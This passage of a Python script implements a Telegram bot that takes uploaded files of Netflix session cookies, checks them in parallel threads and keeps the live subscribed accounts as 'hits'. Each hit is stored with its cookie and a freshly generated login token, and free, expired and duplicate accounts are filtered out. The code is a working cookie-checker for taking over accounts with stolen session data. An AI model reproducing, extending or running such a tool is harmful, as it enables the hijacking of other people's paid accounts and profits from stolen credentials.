                email_key = (decode_netflix_value(info.get("email")) or "").strip().lower()
                if not is_subscribed_account(info):
                    with stats_lock:
                        counts["skipped_free"] += 1
                        done_count[0] += 1
                    continue
                if not is_active_subscription(info):
                    with stats_lock:
                        counts["skipped_expired"] += 1
                        done_count[0] += 1
                    continue
                if email_key:
                    with seen_lock:
                        if email_key in seen_emails:
                            with stats_lock:
                                counts["skipped_dup"] += 1
                                done_count[0] += 1
                            continue
                        seen_emails.add(email_key)
                nft_data, _ = create_nftoken(cookies, 1)
                hit_id = uuid.uuid4().hex[:10]
                with BOT_CACHE_LOCK:
                    BOT_CACHE[hit_id] = {
                        "id": hit_id,
                        "info": info,
                        "cookie": netscape_content,
                        "nftoken": nft_data,
                        "created_at": datetime.now(timezone.utc).isoformat(),
                    }
                with stats_lock:
                    counts["hits"] += 1
                    new_hit_ids.append(hit_id)
                    done_count[0] += 1
            elif last_exc is not None or status_code in retryable_codes:
                with stats_lock:
                    counts["errors"] += 1
                    done_count[0] += 1
            else:
                with stats_lock:
                    counts["bad"] += 1
                    done_count[0] += 1

    def animator():
        while not stop_event.is_set():
            render_progress()
            time.sleep(2.5)

    threads = [threading.Thread(target=worker, daemon=True) for _ in range(num_threads)]
    anim_t = threading.Thread(target=animator, daemon=True)
    for t in threads:
        t.start()
    anim_t.start()
    for t in threads:
        t.join()
    stop_event.set()
    anim_t.join(timeout=1)
    save_bot_cache()

    summary = (
        f"<b>✅ Check Complete</b>\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"• Total Checked: <code>{total}</code>\n"
        f"• Active Hits Stored: <code>{counts['hits']}</code>\n"
        f"• Skipped (Free): <code>{counts['skipped_free']}</code>\n"
        f"• Skipped (Expired): <code>{counts['skipped_expired']}</code>\n"
        f"• Skipped (Duplicate): <code>{counts['skipped_dup']}</code>\n"
        f"• Bad / Errors: <code>{counts['bad'] + counts['errors']}</code>"
    )
    if new_hit_ids:
        tg_edit_message(bot_token, chat_id, status_msg_id, summary + "\n\nSelect a hit below (10/page):", reply_markup=build_hits_selector_keyboard(new_hit_ids, 0, page_size=10))
    else:
        tg_edit_message(bot_token, chat_id, status_msg_id, summary, reply_markup=build_welcome_keyboard())

def handle_document(token, message):
    chat_id = message["chat"]["id"]
    doc = message.get("document") or {}
    file_name = doc.get("file_name") or "upload.txt"
    file_id = doc.get("file_id")
    lower = file_name.lower()
    if not (lower.endswith(".txt") or lower.endswith(".zip")):
        tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "Please send a .txt or .zip file."})
        return
    info_res = tg_api(token, "getFile", {"file_id": file_id})
    file_path = (info_res.get("result") or {}).get("file_path")
    if not file_path:
        tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "❌ Failed to fetch file from Telegram."})
        return
    work_dir = os.path.join(WORK_DIR, uuid.uuid4().hex[:10])
    safe_makedirs(work_dir)
    local_file = os.path.join(work_dir, os.path.basename(file_name))
    try:
        dl = requests.get(f"https://api.telegram.org/file/bot{token}/{file_path}", timeout=60)
        local_file = safe_write_bytes(local_file, dl.content)
        source_path = local_file
        if lower.endswith(".zip"):
            extract_dir = os.path.join(work_dir, "extracted")
            safe_makedirs(extract_dir)
            with zipfile.ZipFile(local_file, "r") as zf:
                zf.extractall(extract_dir)
            source_path = extract_dir
        status_res = tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "⏳ Preparing account check...", "parse_mode": "HTML"})
        status_msg_id = (status_res.get("result") or {}).get("message_id")
        threads = max(4, min(32, int(os.environ.get("RENDER_THREADS", "12"))))
        threading.Thread(target=check_cookies_for_telegram, args=(source_path, token, chat_id, status_msg_id, threads), daemon=True).start()
    except Exception as exc:
        tg_api(token, "sendMessage", {"chat_id": chat_id, "text": f"❌ Error: {_escape_html(exc)}", "parse_mode": "HTML"})

def handle_callback(token, cq):
    cq_id = cq["id"]
    user_id = (cq.get("from") or {}).get("id")
    msg = cq.get("message") or {}
    chat_id = (msg.get("chat") or {}).get("id")
    msg_id = msg.get("message_id")
    data = cq.get("data") or ""
    tg_api(token, "answerCallbackQuery", {"callback_query_id": cq_id})

    if data == "menu:home":
        tg_edit_message(token, chat_id, msg_id, build_welcome_message(), reply_markup=build_welcome_keyboard())
    elif data == "menu:clear":
        if not is_admin(user_id):
            tg_api(token, "answerCallbackQuery", {"callback_query_id": cq_id, "text": "Admin only.", "show_alert": True})
            return
        clear_old_bot_cache()
        tg_edit_message(token, chat_id, msg_id, "🗑️ Old bot hit cache cleared.", reply_markup=build_welcome_keyboard())
    elif data == "menu:config":
        if not is_admin(user_id):
            tg_api(token, "answerCallbackQuery", {"callback_query_id": cq_id, "text": "Admin only.", "show_alert": True})
            return
        cfg_preview = json.dumps(USER_SETUP_CONFIG, indent=2)
        tg_edit_message(token, chat_id, msg_id, f"<b>⚙️ Active Config</b>\n<pre>{_escape_html(cfg_preview[:3500])}</pre>", reply_markup=build_welcome_keyboard())
    elif data.startswith("menu:hits:"):
        page = int(data.split(":")[-1] or 0)
        with BOT_CACHE_LOCK:
            hit_ids = list(BOT_CACHE.keys())
        if not hit_ids:
            tg_edit_message(token, chat_id, msg_id, "No active hits cached yet.", reply_markup=build_welcome_keyboard())
            return
        total_pages = (len(hit_ids) - 1) // 10 + 1
        kb = build_hits_selector_keyboard(hit_ids, page=page, page_size=10)
        tg_edit_message(
            token, chat_id, msg_id,
            f"<b>📦 Active Hits ({len(hit_ids)}) — Page {page + 1}/{total_pages}</b>\nSelect an account:",
            reply_markup=kb,
        )
    elif data.startswith("hit:"):
        parts = data.split(":")
        hid = parts[1] if len(parts) > 1 else ""
        return_page = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
        with BOT_CACHE_LOCK:
            item = BOT_CACHE.get(hid)
        if not item:
            tg_edit_message(token, chat_id, msg_id, "Hit not found in cache.", reply_markup=build_welcome_keyboard())
            return
        text, kb = build_hit_detail_view(item, return_page=return_page)
        tg_edit_message(token, chat_id, msg_id, text, reply_markup=kb)

def run_telegram_bot(token):
    create_base_folders()
    clear_old_bot_cache()
    load_bot_cache()
    register_bot_commands(token)
    offset = 0
    print(f"Telegram bot started. Storage: {DATA_DIR}")
    while True:
        res = tg_api(token, "getUpdates", {"offset": offset, "timeout": 30})
        if not res.get("ok"):
            time.sleep(3)
            continue
        for upd in res.get("result") or []:
            offset = upd["update_id"] + 1
            if "message" in upd:
                msg = upd["message"]
                text = (msg.get("text") or "").strip()
                chat_id = msg["chat"]["id"]
                if text.startswith("/start"):
                    clear_old_bot_cache()
                    tg_api(token, "sendMessage", {
                        "chat_id": chat_id,
                        "text": build_welcome_message(),
                        "parse_mode": "HTML",
                        "reply_markup": build_welcome_keyboard(),
                    })
                elif text.startswith("/clearcache"):
                    user_id = (msg.get("from") or {}).get("id")
                    if not is_admin(user_id):
                        tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "⛔ Admin only."})
                        continue
                    clear_old_bot_cache()
                    tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "🗑️ Old bot hit cache removed."})
                elif text.startswith("/hits"):
                    with BOT_CACHE_LOCK:
                        hit_ids = list(BOT_CACHE.keys())
                    if not hit_ids:
                        tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "No active hits cached yet."})
                    else:
                        total_pages = (len(hit_ids) - 1) // 10 + 1
                        tg_api(token, "sendMessage", {
                            "chat_id": chat_id,
                            "text": f"<b>📦 Active Hits ({len(hit_ids)}) — Page 1/{total_pages}</b>",
                            "parse_mode": "HTML",
                            "reply_markup": build_hits_selector_keyboard(hit_ids, 0, page_size=10),
                        })
                elif "document" in msg:
                    handle_document(token, msg)
            elif "callback_query" in upd:
                handle_callback(token, upd["callback_query"])

def main():
    env_token = (os.environ.get("BOT_TOKEN") or "").strip()
    if not env_token:
        print("BOT_TOKEN environment variable is not set.")
        return
    run_telegram_bot(env_token)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nStopped by user.")
